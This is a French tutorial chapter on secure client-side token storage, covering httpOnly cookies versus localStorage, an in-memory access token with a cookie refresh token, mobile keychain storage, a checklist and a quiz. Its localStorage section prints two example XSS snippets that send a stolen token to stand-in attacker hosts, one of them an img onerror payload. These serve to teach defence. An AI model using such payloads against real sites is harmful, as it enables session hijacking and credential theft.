# Chapitre 11 : Stockage sécurisé des tokens

## 📋 Dans ce chapitre

- Cookies httpOnly vs localStorage vs sessionStorage
- Sécurité mobile (iOS, Android)
- Best practices de stockage
- Rotation et révocation des tokens

---

## 11.1 Options de stockage côté client

### 11.1.1 Comparaison des méthodes

| Critère | Cookies httpOnly | localStorage | sessionStorage | Memory |
|---------|------------------|--------------|----------------|--------|
| **Accessible par JS** | ❌ Non | ✅ Oui | ✅ Oui | ✅ Oui |
| **Vulnérable XSS** | ✅ Non | ❌ Oui | ❌ Oui | ✅ Non |
| **Envoyé auto** | ✅ Oui | ❌ Non | ❌ Non | ❌ Non |
| **Vulnérable CSRF** | 🟡 Oui (avec SameSite) | ✅ Non | ✅ Non | ✅ Non |
| **Persiste après fermeture** | ✅ Oui | ✅ Oui | ❌ Non | ❌ Non |
| **Capacité** | ~4 KB | ~5-10 MB | ~5-10 MB | Illimité |
| **Sécurité** | 🟢 Excellente | 🔴 Faible | 🟡 Moyenne | 🟢 Bonne |

### 11.1.2 ❌ LocalStorage : À éviter !

**Pourquoi localStorage est dangereux :**

```javascript
// ❌ DANGER : Vulnérable aux attaques XSS
localStorage.setItem('token', 'eyJhbGciOiJIUzI1NiIs...');

// Un script malveillant injecté peut voler le token :
const stolenToken = localStorage.getItem('token');
fetch('https://attacker.com/steal', {
    method: 'POST',
    body: JSON.stringify({ token: stolenToken })
});

// OU pire : directement faire des requêtes avec le token volé
```

**Exemple d'attaque XSS réelle :**

```javascript
// Site vulnérable affiche un commentaire sans échapper :
<div>{userComment}</div>

// Attaquant poste :
<img src=x onerror="
    fetch('https://evil.com?token=' + localStorage.getItem('token'))
">

// → Token volé instantanément
```

### 11.1.3 ✅ Cookies httpOnly : La meilleure option

```typescript
// Backend : Définir un cookie httpOnly
res.cookie('accessToken', token, {
    httpOnly: true,      // ⭐ JavaScript ne peut PAS y accéder
    secure: true,        // ⭐ HTTPS uniquement
    sameSite: 'strict',  // ⭐ Protection CSRF
    maxAge: 15 * 60 * 1000,  // 15 minutes
    path: '/'
});

// Frontend : Le cookie est automatiquement envoyé
fetch('/api/protected', {
    credentials: 'include'  // Important !
});

// JavaScript ne peut PAS lire le token → Sécurisé contre XSS
console.log(document.cookie);  // Ne montre PAS les cookies httpOnly
```

---

## 11.2 Stratégie hybride : Memory + Refresh Token

### 11.2.1 Pattern recommandé

```
┌──────────────────────────────────────────────────────┐
│  Access Token (court, 15min)                         │
│  → Stocké en MÉMOIRE (variable JavaScript)          │
│  → Perdu lors du rechargement de page               │
└──────────────────────────────────────────────────────┘

┌──────────────────────────────────────────────────────┐
│  Refresh Token (long, 7 jours)                       │
│  → Stocké en COOKIE httpOnly                         │
│  → Persistant, sécurisé                              │
└──────────────────────────────────────────────────────┘

Avantages :
✓ Access token jamais exposé au stockage
✓ Refresh token protégé par httpOnly
✓ Même si XSS, l'attaquant ne peut voler que temporairement
```

### 11.2.2 Implémentation React

```typescript
// hooks/useAuth.ts
import { create } from 'zustand';
import api from '../utils/api';

interface AuthState {
    accessToken: string | null;
    user: User | null;
    setAccessToken: (token: string) => void;
    logout: () => void;
}

// ⭐ Stockage en mémoire (state global)
export const useAuthStore = create<AuthState>((set) => ({
    accessToken: null,
    user: null,
    
    setAccessToken: (token) => set({ accessToken: token }),
    
    logout: () => {
        set({ accessToken: null, user: null });
        // Le refresh token en cookie sera supprimé côté serveur
        api.post('/auth/logout');
    }
}));
```

```typescript
// utils/api.ts
import axios from 'axios';
import { useAuthStore } from '../hooks/useAuth';

const api = axios.create({
    baseURL: '/api',
    withCredentials: true  // Envoyer les cookies
});

// Intercepteur de requête : Ajouter l'access token
api.interceptors.request.use((config) => {
    const token = useAuthStore.getState().accessToken;
    
    if (token) {
        config.headers.Authorization = `Bearer ${token}`;
    }
    
    return config;
});

// Intercepteur de réponse : Refresh automatique
api.interceptors.response.use(
    (response) => response,
    async (error) => {
        const originalRequest = error.config;
        
        // Si 401 et pas encore retry
        if (error.response?.status === 401 && !originalRequest._retry) {
            originalRequest._retry = true;
            
            try {
                // Appeler l'endpoint de refresh (refresh token en cookie)
                const response = await axios.post(
                    '/api/auth/refresh',
                    {},
                    { withCredentials: true }
                );
                
                const newAccessToken = response.data.accessToken;
                
                // Mettre à jour le store
                useAuthStore.getState().setAccessToken(newAccessToken);
                
                // Retry la requête originale avec le nouveau token
                originalRequest.headers.Authorization = `Bearer ${newAccessToken}`;
                return api(originalRequest);
            } catch (refreshError) {
                // Refresh a échoué → Déconnexion
                useAuthStore.getState().logout();
                window.location.href = '/login';
                return Promise.reject(refreshError);
            }
        }
        
        return Promise.reject(error);
    }
);

export default api;
```

### 11.2.3 Backend : Retourner l'access token en JSON

```typescript
// controllers/auth.controller.ts
export const authController = {
    async login(req: Request, res: Response) {
        const user = await authService.login(req.body.email, req.body.password);
        
        // 1. Générer access token (court)
        const accessToken = generateToken(user, '15m');
        
        // 2. Générer refresh token (long) et le stocker en cookie httpOnly
        const refreshToken = await generateRefreshToken(user.id);
        res.cookie('refreshToken', refreshToken, {
            httpOnly: true,
            secure: true,
            sameSite: 'strict',
            maxAge: 7 * 24 * 60 * 60 * 1000,
            path: '/api/auth/refresh'  // Accessible uniquement pour refresh
        });
        
        // 3. Retourner l'access token en JSON (sera stocké en mémoire)
        res.json({
            accessToken,  // ⭐ Frontend le stocke en mémoire
            user: {
                id: user.id,
                email: user.email,
                role: user.role
            }
        });
    },
    
    async refresh(req: Request, res: Response) {
        const refreshToken = req.cookies.refreshToken;
        
        if (!refreshToken) {
            return res.status(401).json({ error: 'Refresh token required' });
        }
        
        // Vérifier le refresh token
        const userId = await verifyRefreshToken(refreshToken);
        const user = await getUserById(userId);
        
        // Générer un nouveau access token
        const newAccessToken = generateToken(user, '15m');
        
        // Retourner en JSON (pas en cookie)
        res.json({ accessToken: newAccessToken });
    }
};
```

---

## 11.3 Sécurité mobile

### 11.3.1 iOS : Keychain

```swift
// Swift : Stocker un token dans le Keychain
import Security

class KeychainManager {
    static func save(token: String, for key: String) {
        let data = token.data(using: .utf8)!
        
        let query: [String: Any] = [
            kSecClass as String: kSecClassGenericPassword,
            kSecAttrAccount as String: key,
            kSecValueData as String: data,
            kSecAttrAccessible as String: kSecAttrAccessibleWhenUnlockedThisDeviceOnly
        ]
        
        SecItemDelete(query as CFDictionary)  // Supprimer si existe
        SecItemAdd(query as CFDictionary, nil)
    }
    
    static func get(key: String) -> String? {
        let query: [String: Any] = [
            kSecClass as String: kSecClassGenericPassword,
            kSecAttrAccount as String: key,
            kSecReturnData as String: true
        ]
        
        var result: AnyObject?
        SecItemCopyMatching(query as CFDictionary, &result)
        
        guard let data = result as? Data else { return nil }
        return String(data: data, encoding: .utf8)
    }
    
    static func delete(key: String) {
        let query: [String: Any] = [
            kSecClass as String: kSecClassGenericPassword,
            kSecAttrAccount as String: key
        ]
        
        SecItemDelete(query as CFDictionary)
    }
}

// Utilisation
KeychainManager.save(token: "eyJhbGc...", for: "accessToken")
let token = KeychainManager.get(key: "accessToken")
```

### 11.3.2 Android : EncryptedSharedPreferences

```kotlin
// Kotlin : Stocker un token de manière sécurisée
import androidx.security.crypto.EncryptedSharedPreferences
import androidx.security.crypto.MasterKey

class SecureStorage(context: Context) {
    private val masterKey = MasterKey.Builder(context)
        .setKeyScheme(MasterKey.KeyScheme.AES256_GCM)
        .build()
    
    private val encryptedPrefs = EncryptedSharedPreferences.create(
        context,
        "secure_prefs",
        masterKey,
        EncryptedSharedPreferences.PrefKeyEncryptionScheme.AES256_SIV,
        EncryptedSharedPreferences.PrefValueEncryptionScheme.AES256_GCM
    )
    
    fun saveToken(token: String) {
        encryptedPrefs.edit()
            .putString("access_token", token)
            .apply()
    }
    
    fun getToken(): String? {
        return encryptedPrefs.getString("access_token", null)
    }
    
    fun deleteToken() {
        encryptedPrefs.edit()
            .remove("access_token")
            .apply()
    }
}

// Utilisation
val storage = SecureStorage(context)
storage.saveToken("eyJhbGc...")
val token = storage.getToken()
```

### 11.3.3 React Native : react-native-keychain

```typescript
// React Native
import * as Keychain from 'react-native-keychain';

// Sauvegarder
await Keychain.setGenericPassword('user', token, {
    service: 'com.myapp.auth',
    accessible: Keychain.ACCESSIBLE.WHEN_UNLOCKED_THIS_DEVICE_ONLY
});

// Récupérer
const credentials = await Keychain.getGenericPassword({
    service: 'com.myapp.auth'
});

if (credentials) {
    const token = credentials.password;
    console.log('Token:', token);
}

// Supprimer
await Keychain.resetGenericPassword({
    service: 'com.myapp.auth'
});
```

---

## 11.4 Checklist de sécurité

### ✅ Web (navigateur)

- [ ] **Cookies httpOnly** pour les refresh tokens
- [ ] **secure: true** (HTTPS uniquement)
- [ ] **sameSite: 'strict'** (protection CSRF)
- [ ] Access tokens stockés **en mémoire** (pas localStorage)
- [ ] Refresh automatique transparent pour l'utilisateur
- [ ] Déconnexion supprime tous les tokens

### ✅ Mobile (iOS/Android)

- [ ] **Keychain (iOS)** ou **EncryptedSharedPreferences (Android)**
- [ ] Jamais de tokens en plain text
- [ ] Biométrie pour déverrouiller l'accès (optionnel)
- [ ] Déconnexion supprime les tokens du stockage sécurisé

### ✅ Backend

- [ ] Refresh tokens stockés en base de données
- [ ] Tokens révocables (soft delete ou flag)
- [ ] Rotation des refresh tokens (optionnel mais recommandé)
- [ ] Nettoyage régulier des tokens expirés
- [ ] Logs d'audit (qui a utilisé quel token, quand, depuis où)

---

## 📝 Résumé du chapitre

✅ **Ce qu'il faut retenir :**

1. **❌ Jamais localStorage** pour les tokens
2. **✅ Cookies httpOnly** pour les refresh tokens
3. **✅ Mémoire (state)** pour les access tokens
4. **Mobile** : Keychain (iOS) ou EncryptedSharedPreferences (Android)
5. **Refresh automatique** transparent pour l'UX
6. **Révocation** doit être possible côté serveur

---

## 🎯 Quiz du chapitre

**Question 1 :** Pourquoi ne pas utiliser localStorage pour les tokens ?

<details>
<summary>Voir la réponse</summary>

localStorage est accessible par JavaScript, donc vulnérable aux attaques XSS. Un script malveillant injecté peut voler le token et l'envoyer à un serveur malveillant.
</details>

**Question 2 :** Quel est l'avantage de stocker l'access token en mémoire plutôt qu'en cookie ?

<details>
<summary>Voir la réponse</summary>

- Pas de risque CSRF (token pas envoyé automatiquement)
- Token perdu au rechargement de page (fenêtre d'exploitation limitée)
- Combiné avec refresh token en cookie httpOnly = double protection
</details>

---

**Prochaine étape :** [Chapitre 12 - Authentification à deux facteurs (2FA)](./chapitre-12-authentification-2fa.md)

